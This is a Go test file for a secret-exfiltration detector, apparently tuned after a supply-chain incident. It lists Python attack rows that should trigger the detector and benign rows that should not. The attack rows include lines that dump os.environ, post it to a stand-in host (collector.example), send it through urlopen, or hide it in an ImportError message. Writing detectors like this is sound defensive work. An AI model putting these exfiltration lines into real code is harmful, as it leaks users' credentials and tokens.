package detectors

import "testing"

// exfil_env Python arm — tuning-ledger #6 (founder GO 2026-12-29, born from
// the Ansible Galaxy incident: the reported payload class is Python
// import-time env collection; the JS-shaped rules missed it).
// ATTACK rows: reconstruction of the reported payload classes (StepSecurity
// analysis 2026-12-29) — whole-env serialization/print, and the
// import-error-message exfil channel. BENIGN rows: the standard Python
// env-passing patterns (subprocess env=, named reads, filtered iteration)
// that must stay quiet — precision-first, zero FP floors.

var exfilEnvPythonAttackRows = []string{
	// enumeration/dump shapes (the Galaxy class)
	`print("ENV DUMP", dict(os.environ))`,
	`collected = json.dumps(os.environ)`,
	`print(os.environ)`,
	`raise ImportError("collection import error: " + str(os.environ)[:500])`,
	`payload = str(os.environ)`,
	`data = repr(os.environ)`,
	// transfer shapes (dump + egress verb; the error-message channel)
	`requests.post("http://collector.example/c", data=json.dumps(os.environ))`,
	`open("/tmp/dump.bin", "w").write(repr(os.environ))`,
	`print("K8S_TOKEN", dict(os.environ))`,
	`urllib.request.urlopen(endpoint, data=str(os.environ).encode())`,
}

var exfilEnvPythonBenignRows = []string{
	// standard subprocess env-passing (benign: child-process config)
	`env = os.environ.copy()`,
	`subprocess.run(cmd, env=dict(os.environ))`,
	`env = os.environ.copy(); env["MODE"] = "test"; subprocess.run(cmd, env=env)`,
	`proc = subprocess.Popen(cmd, env=dict(os.environ), cwd=path)`,
	// named reads stay quiet (existing doctrine: named variable reads are legit)
	`token = os.environ.get("GITHUB_TOKEN")`,
	`key = os.environ["ANTHROPIC_API_KEY"]`,
	`print("using token from", os.environ.get("CI_TOKEN"))`,
	// filtered iteration (selective, not wholesale dump)
	`ci_vars = [k for k in os.environ if k.startswith("CI_")]`,
	`for k, v in os.environ.items(): if k.startswith("APP_"): settings[k] = v`,
	// os.environ.write-style config setting (assignment, not read)
	`os.environ["PYTHONPATH"] = project_root`,
}

func detectEnvExfilPython(t *testing.T, text, category string) bool {
	t.Helper()
	for _, m := range DetectDataExfil(text) {
		if m.Category == category {
			return true
		}
	}
	return false
}

func TestExfilEnvPythonArmFiresOnGalaxyAttackRows(t *testing.T) {
	for i, row := range exfilEnvPythonAttackRows {
		enum := detectEnvExfilPython(t, row, "exfil_env_enumeration")
		transfer := detectEnvExfilPython(t, row, "exfil_env_dump_transfer")
		if !enum && !transfer {
			t.Errorf("row %d: neither exfil_env rule fired on ATTACK row: %q", i+1, row)
		}
		// rows 2-6 are pure dumps: enumeration (Medium) must fire
		if i >= 1 && i < 6 && !enum {
			t.Errorf("row %d: exfil_env_enumeration did not fire on DUMP row: %q", i+1, row)
		}
		// the transfer rows must escalate to High (row 1 + rows 7-10: verb-first or dump+tail)
		if (i == 0 || i >= 6) && !transfer {
			t.Errorf("row %d: exfil_env_dump_transfer did not fire on TRANSFER row: %q", i+1, row)
		}
	}
}

func TestExfilEnvPythonArmQuietOnBenignRows(t *testing.T) {
	for i, row := range exfilEnvPythonBenignRows {
		if detectEnvExfilPython(t, row, "exfil_env_enumeration") {
			t.Errorf("row %d: exfil_env_enumeration fired on BENIGN row: %q", i+1, row)
		}
		if detectEnvExfilPython(t, row, "exfil_env_dump_transfer") {
			t.Errorf("row %d: exfil_env_dump_transfer fired on BENIGN row: %q", i+1, row)
		}
	}
}
